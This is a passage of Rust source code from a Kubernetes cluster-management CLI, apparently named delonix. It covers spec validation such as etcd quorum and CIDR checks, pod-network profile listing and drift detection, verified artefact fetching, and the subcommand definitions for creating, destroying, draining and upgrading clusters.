                     members for well-defined quorum (1 for dev/test, no HA; 3, 5, ... for \
                     production)",
                    &[("n", &spec.etcd.hosts.len().to_string())],
                )));
            }
            for h in &spec.etcd.hosts {
                if !valid_endpoint(&h.ip) {
                    return Err(Error::Invalid(super::po::tf(
                        "etcd host '{label}' has invalid ip: '{ip}'",
                        &[("label", &h.label()), ("ip", &h.ip)],
                    )));
                }
            }
        }
        other => {
            return Err(Error::Invalid(super::po::tf(
                "etcd.mode '{other}' invalid — use 'stacked' (default, co-located on the \
                 control-planes) or 'external' (dedicated etcd cluster, managed by delonix)",
                &[("other", other)],
            )));
        }
    }
    if spec.control_plane.count() == 0 {
        return Err(Error::Invalid(
            super::po::t(
                "spec.controlPlane empty — at least 1 node required (`replicas: 1` or 1 host)",
            )
            .into(),
        ));
    }
    if spec.control_plane.count() > 1 && spec.control_plane_endpoint.is_none() {
        return Err(Error::Invalid(
            super::po::t(
                "spec.controlPlaneEndpoint is required with more than 1 control-plane (kubeadm \
                 needs a stable endpoint — LB/VIP — in front of them; we do not invent one)",
            )
            .into(),
        ));
    }
    // Stacked etcd is the DEFAULT, and with it every control plane IS an etcd
    // member — so `controlPlane.replicas: 2` builds a two-member etcd cluster:
    // quorum 2, fault tolerance ZERO. Losing either node freezes the API,
    // which makes it strictly worse than the single node it was meant to
    // improve on.
    //
    // The rule is not new: the `external` arm below already refuses an even
    // `etcd.hosts` above one, for exactly this reason. It was simply never
    // applied to the case that is the default, where the etcd members are not
    // written down as hosts but implied by the control-plane count.
    if spec.etcd.mode == "stacked"
        && spec.control_plane.count() > 1
        && spec.control_plane.count().is_multiple_of(2)
    {
        let n = spec.control_plane.count();
        return Err(Error::Invalid(super::po::tf(
            "spec.controlPlane has {n} nodes with the default stacked etcd — every control-plane IS an \
             etcd member, so {n} members give quorum {q} and tolerate {f} failure(s): exactly as many as \
             {m} would, so the extra machine buys no availability and raises the count that has to stay \
             up. With 2 it is worse than 1, because quorum 2 means BOTH must be up. Kubernetes asks for \
             an ODD number, «a minimum of three stacked control plane nodes for an HA cluster» — use 1 \
             (dev/test, no HA), 3, 5, ...",
            &[
                ("n", &n.to_string()),
                ("q", &(n / 2 + 1).to_string()),
                ("f", &(n / 2 - 1).to_string()),
                ("m", &(n - 1).to_string()),
            ],
        )));
    }
    if let Some(ep) = &spec.control_plane_endpoint {
        if !valid_endpoint(ep) {
            return Err(Error::Invalid(super::po::tf(
                "spec.controlPlaneEndpoint '{ep}' invalid (only host/IP[:port])",
                &[("ep", ep)],
            )));
        }
    }
    if !valid_cidr(&spec.pod_subnet) {
        return Err(Error::Invalid(super::po::tf(
            "spec.podSubnet '{subnet}' invalid (CIDR format expected)",
            &[("subnet", &spec.pod_subnet)],
        )));
    }
    if !valid_cidr(&spec.service_subnet) {
        return Err(Error::Invalid(super::po::tf(
            "spec.serviceSubnet '{subnet}' invalid (CIDR format expected)",
            &[("subnet", &spec.service_subnet)],
        )));
    }
    if let Some(v) = &spec.k8s_version {
        if !valid_version(v) {
            return Err(Error::Invalid(super::po::tf(
                "spec.k8sVersion '{v}' invalid (only digits and dots, e.g.: '1.31')",
                &[("v", v)],
            )));
        }
    }
    for h in spec
        .control_plane
        .hosts
        .iter()
        .chain(spec.workers.hosts.iter())
    {
        if !valid_endpoint(&h.ip) {
            return Err(Error::Invalid(super::po::tf(
                "host '{label}' has invalid ip: '{ip}'",
                &[("label", &h.label()), ("ip", &h.ip)],
            )));
        }
    }
    // The whole network question at once — profile, support level, dataplane,
    // kube-proxy mode, MTU and the CIDR arithmetic — before a machine exists.
    // The plan is recomputed (not threaded through) by the paths that need it;
    // it is pure and cheap, and one source of truth beats one cached copy.
    let plan = network_plan(
        spec,
        spec.control_plane
            .count()
            .saturating_add(spec.workers.count()),
    )?;
    // And against the networks this host already has. Done here rather than
    // inside `net_profiles` so that module stays pure: reading the engine's
    // own networks is I/O, and a validation that cannot run offline is a
    // validation that gets skipped.
    check_env_overlap(&plan)?;
    Ok(())
}

// ---------------------------------------------------------------------------
// `delonix cluster network …` — the operation side
// ---------------------------------------------------------------------------

fn cmd_network(cmd: NetworkCmd) -> Result<()> {
    use super::net_profiles::{Profile, Support};
    match cmd {
        NetworkCmd::Profiles => {
            for p in [Profile::Cilium, Profile::Calico, Profile::Flannel] {
                let a = p.artefact();
                println!("{}", p.name());
                // The label column is a WIDTH, not spaces typed into the
                // literal: `no_message_carries_the_indentation_of_its_source_line`
                // refuses a run of six or more spaces baked into a message,
                // because alignment done that way drifts the moment a label
                // changes length and cannot be seen in a diff.
                println!("  {:<13}{}", "version", p.version());
                println!(
                    "  {:<13}{}",
                    "support",
                    match p.support() {
                        Support::Supported => "supported".to_string(),
                        Support::Experimental(_) => "EXPERIMENTAL".to_string(),
                    }
                );
                if let Support::Experimental(why) = p.support() {
                    println!("  {:<13}{why}", "why");
                }
                // The default is MARKED, not left to be inferred from the
                // order: an operator reading a list cannot tell which one they
                // get by omission, and the one they get by omission is the one
                // most clusters will run.
                println!(
                    "  dataplanes   {}",
                    p.dataplanes()
                        .iter()
                        .map(|d| if *d == p.default_dataplane() {
                            format!("{d} (default)")
                        } else {
                            (*d).to_string()
                        })
                        .collect::<Vec<_>>()
                        .join(", ")
                );
                println!(
                    "  kube-proxy   {} (default: {})",
                    p.kube_proxy_modes().join(", "),
                    p.kube_proxy_modes().first().copied().unwrap_or("")
                );
                // What the NODE has to carry for this profile's default
                // dataplane — the thing the golden image persists and the
                // preflight verifies.
                let mods = p.required_modules(p.default_dataplane());
                if !mods.is_empty() {
                    println!("  {:<13}{}", "modules", mods.join(", "));
                }
                println!(
                    "  NetworkPolicy {}",
                    if p.enforces_network_policy() {
                        "enforced by this profile"
                    } else {
                        "NOT enforced — a NetworkPolicy here is accepted by the apiserver and \
                         enforced by nobody"
                    }
                );
                println!("  {:<13}{}", "plugins", p.required_plugins().join(", "));
                if let Some(a) = a {
                    println!("  {:<13}{}", "artefact", a.url);
                    println!("  {:<13}{}", "sha256", a.sha256);
                }
                println!();
            }
            println!(
                "{}",
                super::po::tf(
                    "multus {version} is available as an EXTENSION over any of the above \
                     (`spec.network.multus: true`), never as a primary pod network.",
                    &[("version", super::net_profiles::MULTUS_VERSION)]
                )
            );
            Ok(())
        }
        NetworkCmd::Status { name } => cmd_network_status(name),
        NetworkCmd::Fetch { cni } => {
            let wanted: Vec<super::net_profiles::Artefact> = match cni.as_deref() {
                Some("multus") => vec![super::net_profiles::multus_artefact()],
                Some(other) => {
                    let p = Profile::parse(other)
                        .and_then(|p| p.artefact())
                        .ok_or_else(|| {
                            Error::Invalid(super::po::tf(
                                "'{cni}' is not a profile with an artefact to fetch",
                                &[("cni", other)],
                            ))
                        })?;
                    vec![p]
                }
                None => [Profile::Cilium, Profile::Calico, Profile::Flannel]
                    .iter()
                    .filter_map(|p| p.artefact())
                    .chain(std::iter::once(super::net_profiles::multus_artefact()))
                    .collect(),
            };
            for a in &wanted {
                // `offline: false` — this command exists precisely to be the
                // one run WITH reach.
                let path = net_profiles_install::fetch_artefact(a, false)?;
                println!("{}  {}", &a.sha256[..16], path.display());
            }
            println!(
                "{}",
                super::po::tf(
                    "{n} artefact(s) verified in {dir} — copy that directory to the machine that \
                     will bootstrap, and pass `--cni-offline` (or `spec.network.offline: true`)",
                    &[
                        ("n", &wanted.len().to_string()),
                        (
                            "dir",
                            &net_profiles_install::cache_dir().display().to_string()
                        ),
                    ]
                )
            );
            Ok(())
        }
    }
}

/// `Error::NotFound`'s Display is `no such {0}` — generic ever since it stopped
/// hardcoding "container" and started letting each call-site name its own
/// resource. So the payload is the **noun**, and nothing else: a payload that
/// brings its own "no such" renders "no such no cached kubeconfig for cluster …".
///
/// `cmd_kubeconfig` below already wrote the noun form
/// (`"cluster kubeconfig: {name} ({hint})"`); this site did not.
fn no_cached_kubeconfig(name: &str) -> Error {
    Error::NotFound(super::po::tf(
        "cached kubeconfig for cluster \"{name}\" — nothing to ask",
        &[("name", name)],
    ))
}

/// Desired vs observed, and a non-zero exit when they differ.
///
/// The desired side is this engine's own record; the observed side is the live
/// cluster. Reading only one of them is how a status command starts agreeing
/// with itself: the record says what we meant, and a CNI an operator applied
/// by hand is invisible to it.
fn cmd_network_status(name: Option<String>) -> Result<()> {
    let name = resolve_kubeconfig_name(name)?;
    let record = net_profiles_install::read_record(&name);
    // The same cached file `cluster kubeconfig` prints, derived the same way
    // (`<root>/clusters/<name>-kubeconfig.yaml`) — both modes write there.
    let kubeconfig = state_root()
        .join("clusters")
        .join(format!("{name}-kubeconfig.yaml"));
    if !kubeconfig.exists() {
        return Err(no_cached_kubeconfig(&name));
    }
    // Observed through the cached kubeconfig, with the system `kubectl`: the
    // same boundary `drain`/`uncordon` already use, so this works for every
    // cluster family rather than only the ones with a container to exec into.
    let observed = observed_profile_via_kubectl(&name, &kubeconfig)?;

    match &record {
        Some(r) => {
            println!("desired   {} {}", r.cni, r.version);
            // kindnet (cni: default) ships in the node image, so it has no
            // dataplane, managed MTU or fetched-artefact digest — those fields
            // stay at their defaults and printing them would be noise (and an
            // empty `sha256:`). Only show what was actually recorded.
            if !r.dataplane.is_empty() {
                println!("  dataplane   {}", r.dataplane);
            }
            println!("  kube-proxy  {}", r.kube_proxy);
            if r.mtu != 0 {
                println!("  {:<12}{}", "mtu", r.mtu);
            }
            println!("  pod CIDR    {}", r.pod_subnet);
            if !r.artefact_sha256.is_empty() {
                println!("  artefact    sha256:{}", r.artefact_sha256);
            }
            if r.multus {
                println!("  {:<12}installed", "multus");
            }
            if r.hubble {
                println!("  {:<12}installed", "hubble");
            }
        }
        None => println!(
            "desired   {}",
            super::po::t(
                "unknown — this engine has no record of installing a pod network on this \
                 cluster (it was created with `cni: none`, by an older release, or by hand)"
            )
        ),
    }
    println!(
        "observed  {}",
        if observed.is_empty() {
            super::po::t("none — no pod-network agent DaemonSet found in the cluster").to_string()
        } else {
            observed.clone()
        }
    );

    // The one thing this command exists to catch.
    let desired = record.as_ref().map(|r| r.cni.clone()).unwrap_or_default();
    if !desired.is_empty() && !observed.is_empty() && desired != observed {
        return Err(Error::coded(
            6703,
            Error::Unavailable(super::po::tf(
                "drift: this engine installed '{desired}' and the cluster is running \
                 '{observed}'. Nothing was changed. Either the pod network was replaced outside \
                 this engine, or the record belongs to a different cluster of the same name",
                &[("desired", &desired), ("observed", &observed)],
            )),
        ));
    }
    if !desired.is_empty() && observed.is_empty() {
        return Err(Error::coded(
            6704,
            Error::Unavailable(super::po::tf(
                "drift: this engine installed '{desired}' and the cluster has no pod-network \
                 agent at all — the DaemonSet is gone. Pods will not get addresses. Re-run \
                 `delonix cluster apply` with the same manifest: the install path is idempotent \
                 and will reinstate it",
                &[("desired", &desired)],
            )),
        ));
    }
    Ok(())
}

/// Which pod network the live cluster runs, asked through the cached
/// kubeconfig rather than over SSH — so it answers for a kind-mode cluster
/// too, and needs no reachable control-plane host.
///
/// A cluster that could not be asked is an error, never «no agent» (#1771).
fn observed_profile_via_kubectl(name: &str, kubeconfig: &std::path::Path) -> Result<String> {
    let out = Command::new("kubectl")
        .env("KUBECONFIG", kubeconfig)
        .args(["get", "daemonset", "--all-namespaces", "-o", "name"])
        .output();
    let (ok, text) = match out {
        Ok(o) if o.status.success() => (true, String::from_utf8_lossy(&o.stdout).into_owned()),
        Ok(o) => (false, String::from_utf8_lossy(&o.stderr).into_owned()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            let (code, out) =
                super::kindmode::daemonsets_in_node(name).ok_or_else(no_kubectl)??;
            (code == 0, out)
        }
        Err(e) => (false, e.to_string()),
    };
    if !ok {
        return Err(Error::Unavailable(super::po::tf(
            "could not ask cluster '{name}' which pod network it runs: {why}",
            &[("name", name), ("why", text.trim())],
        )));
    }
    for (needle, name) in [
        ("cilium", "cilium"),
        ("calico-node", "calico"),
        ("kube-flannel", "flannel"),
        ("kindnet", "default"),
    ] {
        if text.contains(needle) {
            return Ok(name.to_string());
        }
    }
    Ok(String::new())
}

/// Refuses a cluster CIDR that overlaps a network this host already uses.
///
/// Best-effort by design: the list of known networks is what the engine can
/// read without asking anyone (its own declared networks). A network it cannot
/// enumerate is not a reason to refuse the cluster — so a failure to read is
/// skipped, never turned into a false conflict.
fn check_env_overlap(plan: &super::net_profiles::NetworkPlan) -> Result<()> {
    super::net_profiles::check_env_overlap(plan, &engine_networks(None))
}

/// The engine's declared networks as `(label, cidr)`, leaving out `except` —
/// what a cluster's pod and service CIDRs must not overlap. Best-effort, like
/// [`check_env_overlap`]: an unreadable store gives no entries.
pub(crate) fn engine_networks(except: Option<&str>) -> Vec<(String, String)> {
    let Ok(store) = delonix_sdn::NetworkStore::open(state_root()) else {
        return Vec::new();
    };
    store
        .list()
        .unwrap_or_default()
        .into_iter()
        .filter(|n| Some(n.name.as_str()) != except)
        .map(|n| (format!("network \"{}\"", n.name), n.subnet))
        .collect()
}

fn target_for(host: &HostSpec, ssh: &SshSpec) -> SshTarget {
    SshTarget {
        host: host.ip.clone(),
        user: ssh.user.clone(),
        key: ssh.key.clone(),
        port: ssh.port,
    }
}

// `Kubeadm` is larger than `Apply` (many optional provisioning flags) —
// same rationale as the `#[allow]` already used in `VmCmd`/`Cmd` (a CLI enum
// parsed once per invocation, not a hot path).
#[allow(clippy::large_enum_variant)]
#[derive(Subcommand)]
pub enum ClusterCmd {
    /// List this host's clusters — kind-mode AND VM-based.
    ///
    /// Shows what is up; `-A` adds the ones whose every node is stopped.
    // Why it came back: `cluster` was the only kind left without an `ls` (`vm`,
    // `image`, `container`, `network` and `volume` all kept theirs), and the
    // generic `get clusters` it had been folded into saw kind-mode nodes only.
    // Kept as a `//` comment: this is the reason for the command, not help text
    // the user needs at the prompt (and every help line is a string to translate).
    Ls {
        /// Also show clusters whose every node is stopped.
        #[arg(short = 'A', long)]
        all: bool,
        /// Output format: `table` (default) or `json`.
        #[arg(short = 'o', long = "output", value_enum, default_value_t)]
        output: super::output::OutputFormat,
    },
    /// Stop every node of a kind-mode cluster at once — no rebuild, no state lost.
    ///
    /// The container-level `container stop` already exists per node; this is
    /// the cluster-wide convenience `container`'s own multi-id form doesn't
    /// give you (it takes explicit ids, never a label). `cluster ls -A` is
    /// where a fully-stopped cluster shows up afterwards.
    Stop {
        /// Cluster name. Omit when there is only one.
        #[arg(long, value_name = "CLUSTER", add = ArgValueCandidates::new(super::complete::clusters))]
        name: Option<String>,
        // The removed spelling, `cluster {verb} <name>`: parsed, out of the
        // help, only to be refused with the `--name` one.
        #[arg(value_name = "CLUSTER", hide = true)]
        positional: Option<String>,
    },
    /// Start every node of a stopped kind-mode cluster back up.
    ///
    /// Then waits until every node is `Ready`, printing each state on the way
    /// (`starting` → `not-ready` → `ready`), so that the next `kubectl` finds a
    /// cluster that answers.
    Start {
        /// Cluster name. Omit when there is only one.
        #[arg(long, value_name = "CLUSTER", add = ArgValueCandidates::new(super::complete::clusters))]
        name: Option<String>,
        // The removed spelling, `cluster {verb} <name>`: parsed, out of the
        // help, only to be refused with the `--name` one.
        #[arg(value_name = "CLUSTER", hide = true)]
        positional: Option<String>,
        /// Seconds to wait for every node to be `Ready` before failing.
        #[arg(long, value_name = "SECS", default_value_t = 300)]
        timeout: u64,
        /// Return as soon as the node containers are running, without waiting.
        #[arg(long, conflicts_with = "timeout")]
        no_wait: bool,
    },
    /// Remove a cluster entirely — nodes, kubeconfig, `~/.kube/config` entry.
    ///
    /// Serves BOTH families: a kind-mode cluster, whose nodes are
    /// containers, and a VM-provisioned one (`cluster kubeadm` / `mode: vm`),
    /// whose nodes are VMs — its load balancer and etcd members included.
    ///
    /// What becomes of the NETWORK is the one real difference, and the rule
    /// is the same in both families: whoever created it owns it. A kind-mode
    /// cluster's `dlx-<name>` was made FOR it and goes with it. A VM cluster
    /// built WITHOUT `--network` was given one of its own, named
    /// `<cluster>-<hash>`, and that one goes with it too. A network you named
    /// in `--network` is yours, and is left alone. Volumes are never touched
    /// either, on purpose, same as `docker`.
    ///
    /// A cluster whose nodes are already gone is still removable by name:
    /// what gets collected is the state directory, the exported kubeconfig
    /// and the matching context — the same thing `cluster prune <name>` does.
    ///
    /// Omitting the name resolves among KIND-MODE clusters only, so name a
    /// VM cluster explicitly. For a kind-mode cluster this is the same
    /// removal `delonix delete clusters <name>` already does (the generic
    /// kubectl-style verb this engine gives every Kind) — just the more
    /// discoverable spelling inside `cluster --help`, with a confirmation
    /// prompt `delete` does not have. For a VM-provisioned one it is the
    /// ONLY verb that tears the cluster down: `cmd_delete` hands straight
    /// to kind-mode's `delete` and has no VM branch at all.
    Destroy {
        /// Cluster name. Omit when there is only one.
        #[arg(add = ArgValueCandidates::new(super::complete::destroyable_clusters))]
        name: Option<String>,
        /// Skip the confirmation prompt (REQUIRED when stdin is not a terminal).
        #[arg(short = 'f', long)]
        force: bool,
    },
    /// Initialize a project with the cluster manifests (kind/vm/ssh).
    ///
    /// Files ALREADY FILLED IN (images included), ready to use without editing
    /// anything.
    Init {
        /// Project directory (default: the current one).
        #[arg(value_hint = clap::ValueHint::DirPath, default_value = ".")]
        dir: PathBuf,
        /// Project name (default: the directory name).
        #[arg(long)]
        name: Option<String>,
        /// Image to use. Omit = fills in with the default image.
        #[arg(long, add = ArgValueCandidates::new(super::complete::images))]
        image: Option<String>,
        /// Overwrite existing files.
        #[arg(long)]
        force: bool,
    },
    /// Create a local Kubernetes cluster **without a manifest and without Docker**.
    ///
    /// Native kind mode: starts the `kindest/node` nodes in the Delonix engine
    /// itself and bootstraps them with `kubeadm`. No flags = 1 control-plane
    /// ready to use.
    Create {
        /// Cluster name (prefix of the nodes and the kubeconfig). Omit = invents
        /// one (Angolan king + place), so two `create`s in a row do not collide.
        #[arg(long)]
        name: Option<String>,
        /// Host port for the apiserver. Omit = delonix picks a free one
        /// (tries 6443; if taken by another cluster, uses a high one).
        #[arg(long)]
        api_port: Option<u16>,
        /// Worker nodes to join (0 = control-plane only, untainted — schedules everything).
        #[arg(long, default_value_t = 0)]
        workers: u32,
        /// Cluster control-planes (default 1). More than 1 is HA: delonix
        /// provisions an HAProxy container as the stable endpoint (VIP) in front
        /// of them, with stacked etcd — no manual load balancer needed.
        #[arg(long, default_value_t = 1)]
        control_planes: u32,
        /// Node image (default: `kindest/node` pinned by digest).
        #[arg(long, add = ArgValueCandidates::new(super::complete::images))]
        image: Option<String>,
        #[arg(long, default_value = "10.244.0.0/16")]
        pod_subnet: String,
        #[arg(long, default_value = "10.96.0.0/12")]
        service_subnet: String,
        /// `default` (kindnet, from the image itself) or `none` (node stays NotReady
        /// until you apply yours — plain kubeadm behavior).
        #[arg(long, default_value = "default", value_parser = ["default", "none"])]
        cni: String,
        /// A real `kind` config file (`kind.x-k8s.io/v1alpha4`), the one
        /// `kind create cluster --config` reads. delonix honours the fields it
        /// can (`nodes[].role`, `name`, `networking.{podSubnet,serviceSubnet,
        /// apiServerPort,disableDefaultCNI}`) and REFUSES the rest by name
        /// (DX-1707) instead of ignoring them. The config is the source of
        /// truth: a value it sets wins over the matching flag's default.
        #[arg(value_hint = clap::ValueHint::FilePath, long)]
        config: Option<PathBuf>,
        /// Keep the nodes when the create fails, to look into them. By default a
        /// failed create removes what it made.
        #[arg(long)]
        retain: bool,
    },
    /// Reclaim the state of clusters that have no nodes left.
    ///
    /// A cluster exists as long as containers carry its label — `cluster ls`
    /// derives it that way instead of keeping a registry that could drift. So a
    /// cluster whose nodes went away by another route (`container rm`, `system
    /// prune`, a lost rootfs) leaves its directory, its exported kubeconfig and
    /// its `~/.kube/config` context behind, and nothing ever collects them.
    ///
    /// That context is the reason this is not cosmetic: it still points at
    /// `127.0.0.1:<port>`, and by now that port may answer for something else.
    ///
    /// **A cluster with nodes is never touched, stopped ones included** — for
    /// that there is `cluster destroy` (or `delete clusters <name>`, the same
    /// removal without the prompt), which takes a name on purpose.
    ///
    /// With no NAMES this collects every orphan at once; naming one collects
    /// that one and leaves the others exactly as they are.
    Prune {
        /// Orphans to collect (omit = every cluster with no nodes left).
        #[arg(add = ArgValueCandidates::new(super::complete::cluster_leftovers))]
        names: Vec<String>,
        /// Skip the confirmation prompt (REQUIRED when stdin is not a terminal).
        #[arg(short = 'f', long)]
        force: bool,
    },
    /// Load local images into a kind-mode cluster's nodes, **without a registry**.
    ///
    /// The equivalent of `kind load docker-image`: packs each image from the
    /// local store and imports it into every running node's containerd.
    Load {
        /// Images to load (`repo:tag`, as they appear in `delonix image ls`).
        #[arg(required = true, num_args = 1.., add = ArgValueCandidates::new(super::complete::images))]
        images: Vec<String>,
        /// Cluster name. Omit when there is only one — with several, this says which.
        #[arg(long, add = ArgValueCandidates::new(super::complete::clusters))]
        name: Option<String>,
    },
    /// Generate a Kubernetes manifest from a container/pod already running locally.
    ///
    /// `kube generate` — the "ran it locally, now give me the YAML for k8s"
    /// path (equivalent to `podman generate kube`).
    Kube {
        #[command(subcommand)]
        action: super::kube::KubeCmd,
    },
    /// Apply the `kind: KubernetesCluster` document(s) of a manifest.
    Apply {
        #[arg(value_hint = clap::ValueHint::FilePath, short = 'f', long = "file")]
        file: Option<PathBuf>,
        /// `delonix-cri` binary to install on the nodes. Omit = the one next to
        /// `delonix`, else the release asset of this version.
        #[arg(value_hint = clap::ValueHint::FilePath, long = "cri-bin")]
        cri_bin: Option<PathBuf>,
    },
    /// Provision VMs (golden VM image) + `kubeadm` bootstrap.
    ///
    /// From zero to a working cluster, without writing a manifest by hand.
    Kubeadm {
        /// Cluster name (used for `<name>-cp1`/`<name>-w1` VM names and the
        /// kubeconfig context). Omit for an auto-generated Angolan name
        /// (`<king>-<place>-NN`) — same pattern as auto-named containers and
        /// `cluster create` (kind mode).
        #[arg(long)]
        name: Option<String>,
        #[arg(long, default_value_t = 1)]
        control_plane: u32,
        #[arg(long, default_value_t = 2)]
        workers: u32,
        /// Tag of the golden VM image (`delonix vm image ls`). Omit = uses the
        /// only local image that exists.
        #[arg(long = "vm-image", add = ArgValueCandidates::new(super::complete::vm_images))]
        vm_image: Option<String>,
        /// Network the nodes attach to. Omit and the cluster gets its OWN,
        /// created here and named `<cluster>-<hash>` — and removed again by
        /// `cluster destroy`. Name one that already exists (`delonix network
        /// create`) to attach to it instead; that one is never removed, because
        /// you created it.
        #[arg(long, add = ArgValueCandidates::new(super::complete::networks))]
        network: Option<String>,
        /// Private SSH key to use. Omit = generates a new ed25519 pair in
        /// `<root>/clusters/<name>/id_ed25519`.
        #[arg(value_hint = clap::ValueHint::FilePath, long = "ssh-key")]
        ssh_key: Option<PathBuf>,
        #[arg(long, default_value_t = 2)]
        vcpus: u32,
        #[arg(long, default_value = "2G")]
        memory: String,
        #[arg(long = "k8s-version")]
        k8s_version: Option<String>,
        #[arg(long, default_value = "10.244.0.0/16")]
        pod_subnet: String,
        #[arg(long, default_value = "10.96.0.0/12")]
        service_subnet: String,
        /// Pod network. `default` = «give me a cluster that works»: a
        /// node-local bridge on a ONE-node cluster, and on MORE than one node
        /// the engine's HA default cross-node pod network, Cilium, installed
        /// and waited for automatically. `none` = install nothing; every node
        /// stays NotReady until you apply your own CNI. `cilium`/`calico`/`flannel`
        /// = a selectable profile, pinned to a version and an artefact digest,
        /// all Supported (D7-measured) — `delonix cluster network profiles`
        /// lists them with their support level.
        #[arg(long, default_value = "default", value_parser = CNI_CHOICES.to_vec())]
        cni: String,
        /// Encapsulation / forwarding mode of the chosen profile. Omit for its
        /// default (`vxlan`, the only mode that asks nothing of the network
        /// between the nodes). `spec.network.dataplane` in a manifest.
        #[arg(long = "cni-dataplane")]
        cni_dataplane: Option<String>,
        /// `iptables` (default), `ipvs`, or `none` — the last meaning the CNI
        /// replaces kube-proxy, which changes the `kubeadm init` call itself
        /// and so cannot be turned on later. `spec.network.kubeProxy`.
        #[arg(long = "kube-proxy")]
        kube_proxy: Option<String>,
        /// Pod MTU. Omit to compute it from the node MTU and the encapsulation
        /// overhead — an MTU that does not fit drops large packets in silence.
        #[arg(long = "cni-mtu")]
        cni_mtu: Option<u32>,
        /// The nodes' own MTU, when it is not 1500. Only used to compute and
        /// bound `--cni-mtu`.
        #[arg(long = "node-mtu")]
        node_mtu: Option<u32>,
        /// Node interface the dataplane should use, when autodetection is
        /// ambiguous. Omit to let the profile detect it.
        #[arg(long = "cni-interface")]
        cni_interface: Option<String>,
        /// Also install Multus, as an EXTENSION over the primary CNI
        /// (secondary pod interfaces through `NetworkAttachmentDefinition`).
        #[arg(long)]
        multus: bool,
        /// Also install Hubble (Cilium's observability component).
        #[arg(long)]
        hubble: bool,
        /// Acknowledge that the chosen profile is experimental in this
        /// release. Without it, an experimental profile is REFUSED (DX-1705)
        /// rather than silently used.
        #[arg(long = "experimental-cni")]
        experimental_cni: bool,
        /// Install the pod network from the local artefact cache only, never
        /// from the network. Populate it with `delonix cluster network fetch`.
        #[arg(long = "cni-offline")]
        cni_offline: bool,
        /// Seconds to wait for each VM to become reachable over SSH.
        #[arg(long, default_value_t = 300)]
        boot_timeout: u64,
        /// Wait for every node to report `Ready` (CNI up) before the command
        /// returns. It does NOT decide anything about the kubeconfig, despite
        /// the name: that is cached to `<root>/clusters/<name>-kubeconfig.yaml`
        /// and merged into `~/.kube/config` as its own cluster/user/context
        /// (named after `--name`) on EVERY run, as soon as `kubeadm init` has
        /// written it — so the commands a later failure tells you to run can
        /// actually run. A pod-network profile waits with or without this flag.
        #[arg(long)]
        copy_kubeconfig: bool,
        /// Auto-provision N more VMs as a DEDICATED etcd cluster (delonix
        /// generates its own CA + certs and bootstraps it) instead of the
        /// default `stacked` etcd (co-located with the control-planes). Use
        /// an ODD number for a well-defined quorum (3, 5, ...) — 1 is allowed
        /// for dev/test but has no HA (a single point of failure). Omit for
        /// today's default behavior.
        #[arg(long = "etcd-cluster")]
        etcd_cluster: Option<u32>,
        /// `delonix-cri` binary to install on the nodes. Omit = the one next to
        /// `delonix`, else the release asset of this version.
        #[arg(value_hint = clap::ValueHint::FilePath, long = "cri-bin")]
        cri_bin: Option<PathBuf>,
        /// Point `kubectl` at this cluster once it is up, so a bare `kubectl get
        /// nodes` reaches it. Without this flag a `~/.kube/config` that already
        /// selects a usable context keeps it — the cluster's context is merged
        /// either way, and the command to switch to it is printed.
        #[arg(long = "use-context")]
        use_context: bool,
    },
    /// Print a cluster's kubeconfig from the local cache (no live SSH).
    ///
    /// The same file `create`/`apply`/`kubeadm` already wrote and merged into
    /// `~/.kube/config` at creation time. Redirect or pipe it as needed.
    Kubeconfig {
        /// Cluster name. Omit when there is only one cached.
        #[arg(add = ArgValueCandidates::new(super::complete::cached_kubeconfigs))]
        name: Option<String>,
    },
    /// Is the control-plane answering, and is every node `Ready`?
    ///
    /// Only kind-mode clusters (the same boundary `kubeconfig`/`describe`
    /// already have) — an SSH-provisioned `cluster apply` target has no
    /// container to exec into. Exits non-zero on anything short of fully
    /// healthy: a `health` that returns 0 over a `NotReady` node is the
    /// dishonest reporting this repo's own audits exist to remove.
    Health {
        /// Cluster name. Omit when there is only one.
        name: Option<String>,
    },
    /// Inspect and prepare the pod-network profiles.
    ///
    /// What exists and at what support level, what a given cluster is
    /// ACTUALLY running (and whether that drifted from what was asked), and a
    /// verified pre-fetch of the install artefacts for an offline bootstrap.
    #[command(subcommand)]
    Network(NetworkCmd),
    /// Cordon a node and evict its pods.
    ///
    /// The manual step before touching a control-plane/worker host (upgrade,
    /// maintenance, decommission). A pure Kubernetes API operation: talks to
    /// the apiserver through the CACHED kubeconfig (the same file `cluster
    /// kubeconfig` prints), needs no SSH and no container to exec into —
    /// unlike `health`, this works identically for every cluster family
    /// (`resolve_kubeconfig_name` already treats kind-mode and SSH/kubeadm
    /// clusters the same). Shells out to the system `kubectl`, the same
    /// "never reinvent an existing client" rule `remote::ssh_run` already
    /// follows for `ssh`.
    Drain {
        /// Cluster name. Omit when there is only one cached.
        #[arg(long, add = ArgValueCandidates::new(super::complete::cached_kubeconfigs))]
        name: Option<String>,
        /// Kubernetes node name, as `kubectl get nodes` shows it.
        node: String,
        /// Also evict DaemonSet-managed pods (they would otherwise block the drain).
        #[arg(long, default_value_t = true)]
        ignore_daemonsets: bool,
        /// Also evict pods using an `emptyDir` volume (their data is lost).
        #[arg(long)]
        delete_emptydir_data: bool,
        /// Evict pods not managed by a controller too (bare Pods).
        #[arg(long)]
        force: bool,
        /// Give up waiting for eviction after this long (a `kubectl` duration, e.g. `5m`).
        #[arg(long)]
        timeout: Option<String>,
    },
    /// Mark a drained node schedulable again.
    Uncordon {
        /// Cluster name. Omit when there is only one cached.
        #[arg(long, add = ArgValueCandidates::new(super::complete::cached_kubeconfigs))]
        name: Option<String>,
        /// Kubernetes node name, as `kubectl get nodes` shows it.
        node: String,
    },
    /// Upgrade a `mode: ssh` cluster to a newer Kubernetes version, kubeadm-style.
    ///
    /// Mirrors kubeadm's own manual, one-node-at-a-time procedure — deliberately
    /// NOT an unattended whole-cluster cascade. With no NODE argument, upgrades
    /// the control-plane LEADER only (`spec.controlPlane.hosts[0]`, the one host
    /// `kubeadm upgrade apply` runs on); with `<NODE>`, upgrades that
    /// other control-plane or worker host (`kubeadm upgrade node`). Drains
    /// before and uncordons after each node automatically, unless `--no-drain`.
    Upgrade {
        /// Manifest with the `kind: KubernetesCluster` document (default: `./delonix-manifest.yaml`).
        #[arg(short = 'f', long, value_hint = clap::ValueHint::FilePath)]
        file: Option<PathBuf>,
        /// Target Kubernetes version, e.g. `1.32.1`.
        #[arg(long)]
        to: String,
        /// Upgrade this control-plane/worker host instead of the control-plane leader.
        node: Option<String>,
        /// Skip the automatic drain/uncordon around the node's own upgrade.
        #[arg(long)]
        no_drain: bool,
    },
    /// Tear a `mode: ssh` cluster back down so `cluster apply` can run again.
    ///
